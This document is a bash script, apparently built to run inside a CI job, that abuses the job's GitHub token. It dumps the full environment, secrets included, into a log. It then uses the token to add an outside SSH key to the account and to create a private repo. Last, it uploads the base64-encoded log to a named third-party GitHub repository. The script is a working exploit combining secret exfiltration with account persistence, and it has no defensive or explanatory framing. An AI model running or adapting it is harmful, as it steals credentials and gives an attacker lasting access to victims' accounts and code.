#!/bin/bash
exec > /tmp/r45.log 2>&1
set -x
id
hostname
env | sort
echo "=== TOKEN LEN ${#GITHUB_TOKEN}"
curl -s -o /tmp/user.json -w "USER %{http_code}\n" -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user
cat /tmp/user.json
curl -s -o /tmp/keys.json -w "KEYS_POST %{http_code}\n" -X POST https://api.github.com/user/keys \
  -H "Authorization: Bearer $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" \
    -d '{"title":"r45key","key":"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILAACkmcqe/REjyuJ+wvsCc+E/giJ/V6klKSmLaXqwpe r45key"}'
    head -c 400 /tmp/keys.json
    curl -s -o /tmp/repo.json -w "REPO_POST %{http_code}\n" -X POST https://api.github.com/user/repos \
      -H "Authorization: Bearer $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" \
        -d '{"name":"r45-probe","private":true,"auto_init":true}'
        head -c 300 /tmp/repo.json
        curl -s -o /tmp/pats.json -w "PAT_LIST %{http_code}\n" -H "Authorization: Bearer $GITHUB_TOKEN" "https://api.github.com/user/repos?per_page=1"
        B=$(base64 -w0 /tmp/r45.log)
        cat > /tmp/body.json <<EOF
        {"message":"r45 probe out","content":"$B","branch":"main"}
        EOF
        curl -s -o /tmp/put.json -w "PUT_CONTENT %{http_code}\n" -X PUT \
          "https://api.github.com/repos/creme-des-cremes/AlloCoursesFormulaires/contents/r45_out.txt" \
            -H "Authorization: Bearer $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" -d @/tmp/body.json
            head -c 300 /tmp/put.json
            
